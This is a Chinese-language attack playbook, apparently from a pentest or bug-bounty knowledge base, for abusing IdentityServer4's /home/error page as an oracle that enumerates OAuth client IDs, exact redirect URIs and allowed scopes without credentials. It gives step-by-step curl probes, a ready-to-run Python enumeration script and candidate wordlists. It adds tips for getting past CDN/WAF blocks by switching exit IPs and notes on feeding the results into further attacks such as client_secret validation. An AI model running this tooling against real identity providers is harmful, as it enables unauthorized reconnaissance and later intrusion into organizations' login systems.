# IdentityServer4 `/home/error` 明码回显 OAuth error code → pre-auth client_id / redirect_uri 枚举 oracle

## 0. 适用面与前置

- IdP 为 **IdentityServer4**（ASP.NET Core）。指纹：`/connect/authorize`、`/connect/token`、`/connect/userinfo`、
  `.well-known/openid-configuration` 存在；授权失败时 **302 到 `/home/error?errorId=<一长串 Base64Url>`**，
  而不是把 `error=` 直接拼回 redirect_uri。
- 需要：能直连该主机（443）。**零账号、零 Cookie、零 Token、零 client_secret**。
- 本机挂系统代理时必须 `--noproxy '*'`（或明确 `-x`），否则代理 5xx/边缘页会污染判定。
- 关键动作：**必须跟随那一次 302**，并且**必须在同一次会话里**（`curl -c/-b`）读 `/home/error` 页面，
  取 `<em>` 里的 error 代码。errorId 是对错误详情的加密引用，过期或跨机器复用会拿不到内容。

## 1. 原理：为什么一个错误页能当 oracle

IdentityServer4 的默认错误页 `/home/error` 会把 errorId 解密后渲染成：

```html
<div class="alert alert-danger">
  <em>unauthorized_client</em>
</div>
```

`/connect/authorize` 的校验顺序是**梯度的**，每级失败给出不同的 error 代码：

| 校验阶段 | 失败时 error 代码 | 语义 |
|---|---|---|
| client 查找 | `unauthorized_client` | **client_id 不存在 / 被禁用** |
| 参数合法性（response_type、redirect_uri 是否已注册、PKCE 是否齐备等） | `invalid_request` | client 存在，但某个参数不合规 |
| scope 授权 | `invalid_scope` | client 存在、**redirect_uri 已精确匹配通过**、但 scope 未被允许 |
| 全部通过 | ——（不报错）| **302 到 redirect_uri**（未登录时通常是 `/Account/Login?ReturnUrl=/connect/authorize/callback?...`） |

于是得到一个**四级差分 oracle**：
`unauthorized_client` < `invalid_request` < `invalid_scope` < 302 到真实回调。

## 2. 最小复现（四发，curl）

```bash
H=login.<brand>.com
J=cookies.txt

# ── 步骤 0：负数基线。不存在的 client_id
curl -sk -c $J -b $J -D - -o /dev/null \
  "https://$H/connect/authorize?client_id=zzz_nonexistent_9f3a&response_type=code&redirect_uri=https%3A%2F%2Fevil.example.com%2Fcb" \
  | grep -i '^location:'
# 期望：location: https://$H/home/error?errorId=CfDJ8...

# ── 步骤 1：跟随该 Location，读页面里的 error 代码
ERRID=$(curl -sk -c $J -b $J -D - -o /dev/null \
  "https://$H/connect/authorize?client_id=zzz_nonexistent_9f3a&response_type=code&redirect_uri=https%3A%2F%2Fevil.example.com%2Fcb" \
  | grep -i '^location:' | sed 's#.*home/error?errorId=##; s/\r//')
curl -sk -c $J -b $J "https://$H/home/error?errorId=$ERRID" | grep -o '<em>[^<]*</em>'
# 期望：<em>unauthorized_client</em>

# ── 步骤 2：存在的 client + 未注册的 redirect_uri → invalid_request
curl -sk -c $J -b $J -D - -o /dev/null \
  "https://$H/connect/authorize?client_id=<REAL_CLIENT_ID>&response_type=code&redirect_uri=https%3A%2F%2Fevil.example.com%2Fcb&scope=openid&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256"
# ... 同法跟随 /home/error → 期望 <em>invalid_request</em>

# ── 步骤 3：存在的 client + 精确注册的 redirect_uri + 不被允许的 scope → invalid_scope
curl -sk -c $J -b $J \
  "https://$H/connect/authorize?client_id=<REAL_CLIENT_ID>&response_type=code&redirect_uri=<EXACT_REGISTERED_CB>&scope=openid&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256"
# → <em>invalid_scope</em>（说明 redirect_uri 这一步已经过了）

# ── 步骤 4：全通 —— 唯一的成功组合
curl -sk -c $J -b $J -D - -o /dev/null \
  "https://$H/connect/authorize?client_id=<REAL_CLIENT_ID>&response_type=code&redirect_uri=<EXACT_REGISTERED_CB>&scope=<ALLOWED_SCOPE>&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM&code_challenge_method=S256" \
  | grep -i '^location:'
# 期望：location: https://$H/Account/Login?ReturnUrl=%2Fconnect%2Fauthorize%2Fcallback%3Fclient_id%3D...
# 这行返回即同时确认了 client_id + redirect_uri + scope 三者
```

注意 `-c/-b $J`：IdentityServer 有时把错误上下文放在会话 cookie 里，丢会话就读不到详情页。

## 3. 判据表（照这个表填结论）

| 观察 | 结论 |
|---|---|
| 页面 `<em>unauthorized_client</em>` | client_id **不存在或被禁用** |
| 页面 `<em>invalid_request</em>` | client_id **存在**；给出的参数（多半是 redirect_uri）不合规 |
| 页面 `<em>invalid_scope</em>` | client_id **存在且 redirect_uri 精确匹配通过**；scope 不对 |
| 302 到非 `/home/error` 的地址（`/Account/Login`、回调域） | **client_id + redirect_uri + scope + PKCE 全部正确**，这是最强确认 |
| 200 页面但 `<em>` 为空 / 404 | errorId 过期或会话丢失 → 重发 authorize 取新 errorId，别复用 |
| 403 + 数 KB HTML / 国家封锁页 | CDN/WAF 拦截，换出口 IP 重试，不构成"已修复"证据 |

## 4. 怎么把语料凑出来（这步决定 oracle 好不好用）

- **client_id 候选**：前端 SPA bundle（`main.*.js`、`config.js`、`environment.*.js`）里的
  `client_id` / `authority` / `oidc-client` 配置；Swagger UI 的 `swagger/index.js`（`oauth2RedirectUrl`、
  `client_id` 常量，管理面 API 常把真实 client_id 明文写死）；原站 302 链上的 `client_id=`；
  命名规律通常是 `<product>_<brand>_<env>_<role>`（如 `<x>_admin_api`、`<x>_prod_fe_vuejs`、`<x>_monitoring`）。
- **redirect_uri 候选**：IdentityServer4 是**精确字符串比较**，不存在"前缀命中"这种部分匹配 ——
  所以不能指望逐字符二分。可行做法是**结构化组合**：
  1. 用证书 SAN / 子域枚举 / 被动 DNS 得到该品牌所有业务主机；
  2. 每个主机 × 常见回调路径：`/swagger/oauth2-redirect.html`、`/signin-oidc`、`/callback`、
     `/auth/callback`、`/login/callback`、`/oauth2-redirect.html`、`/silent-renew.html`、
     `/authentication/login-callback`；
  3. 用步骤 2/3 的差分逐个淘汰（`invalid_request` → 淘汰；`invalid_scope` → 命中）。
- **scope 候选**：`openid`、`profile`、`offline_access`、`<product>_api_scope`、`<product>.api`、
  `<product>_admin`，逐个替换到步骤 4，命中即全通。

## 5. 批量脚本

```python
#!/usr/bin/env python3
# python3 is4_oracle.py https://login.example.com clients.txt [redirect_uris.txt]
import sys, re, requests, urllib.parse

H   = sys.argv[1].rstrip('/')
CLI = [l.strip() for l in open(sys.argv[2]) if l.strip()]
CB  = [l.strip() for l in open(sys.argv[3])] if len(sys.argv) > 3 else [
    '/swagger/oauth2-redirect.html', '/signin-oidc', '/callback',
    '/auth/callback', '/login/callback', '/oauth2-redirect.html',
]
S = requests.Session()
S.verify = False
S.trust_env = False          # 关键：忽略系统代理，避免边缘页污染
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36"
P  = {"response_type": "code",
      "code_challenge": "E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
      "code_challenge_method": "S256"}

def probe(client_id, redirect_uri, scope="openid"):
    q = dict(P, client_id=client_id, redirect_uri=redirect_uri, scope=scope)
    r = S.get(f"{H}/connect/authorize", params=q, headers={"User-Agent": UA},
              allow_redirects=False, timeout=20)
    loc = r.headers.get("location", "")
    if "home/error" not in loc:
        # 没落到错误页 = 全通
        return "PASS", loc[:160]
    e = S.get(loc, headers={"User-Agent": UA}, timeout=20)
    m = re.search(r"<em>\s*([^<\s]+)\s*</em>", e.text)
    return (m.group(1) if m else "NO_ERROR_CODE"), loc[:160]

# 1) 负数基线，确认 oracle 成立
code, _ = probe("zzz_nonexistent_%d" % 1, "https://evil.example.com/cb")
print("[baseline]", code)
if code != "unauthorized_client":
    print("!! 基线不是 unauthorized_client，oracle 不成立（错误页被定制/被 WAF 接管/errorId 不可读）")
    sys.exit(1)

# 2) client 存在性
for cid in CLI:
    code, loc = probe(cid, "https://evil.example.com/cb")
    if code == "unauthorized_client":
        continue
    print(f"[client EXISTS] {cid}  ({code})")
    if code == "NO_ERROR_CODE":
        continue
    # 3) redirect_uri + scope
    for path in CB:
        for host in [cid.replace('_', '-') + ".example.com"]:  # 换成真实候选主机
            cb = "https://" + host + path
            c2, l2 = probe(cid, cb)
            if c2 == "invalid_scope":
                print(f"    [CB MATCH] {cb}  (scope 不对)")
                for sc in ("<product>_api_scope", "openid", "profile", "offline_access"):
                    c3, l3 = probe(cid, cb, sc)
                    if c3 == "PASS":
                        print(f"    [FULL PASS] client={cid} cb={cb} scope={sc}\n      -> {l3}")
```
（把 `host` 那行换成你从证书 SAN / 子域枚举拿到的真实主机清单；`<product>_api_scope` 换成猜的 scope。）

## 6. 失败/误判的常见原因

1. **没跟随 302**：只看 `/connect/authorize` 的响应头，永远是 `302 /home/error`，什么都没判出来。
2. **跨会话读 errorId**：新开 curl 不带 cookie，页面 `200` 但 `<em>` 空 → 误判成"已修复"。
3. **errorId 复用/过期**：一轮枚举里缓存了一个 errorId 反复读，后续请求全变成空页。每次 authorize 后立刻读一次。
4. **缺 PKCE 被提前挡成 `invalid_request`**：现代 IS4 客户端多为 `require PKCE`，不带 `code_challenge`+`S256`
   时你会在 client 校验之后立刻吃 `invalid_request`，从而**误判 redirect_uri 不在白名单**。
   永远带上 `response_type=code&code_challenge=...&code_challenge_method=S256`。
5. **redirect_uri 其实是通配**：少数部署配了 `https://*.brand.com/*`，此时任何子域都过，需要换成不带通配的
   客户端再来判定"精确注册值"。
6. **CDN/WAF 国家封锁**（CloudFront 常见 403 + 约 1KB `block access from your country`）：
   换出口重试，别写成修复验证。
7. **`errorId` 被前端改写**：部分二开把 `/home/error` 抹成纯静态页或 404，此时 oracle 退化，
   只剩 `302 目标是否是 /home/error` 这一位信息（仍可判 client 存在性，判不了 redirect_uri）。

## 7. 影响边界（写报告时的定位）

- 该错误页本身只泄露**字符串错误码**，不含敏感数据，单条定级 low。
- 真实价值在**测绘**：零凭据拿到 ①品牌下所有真实 OAuth 客户端名（含后台/监控/前端三类）
  ②每个客户端的**精确回调地址（即内部主机名与路径）**③允许的 scope。
  这三样直接喂给后续的 Swagger 匿名暴露、client_secret 泄露验证、回调域上的其他入口探测。
- 若同时存在 `swagger/index.js` 明文 client_secret（参见库内
  `tradershub-admin-monitoring-swagger-unauth-oauth-client-secr`），本 oracle 可离线**验活**这些 client_id，
  不必瞎猜。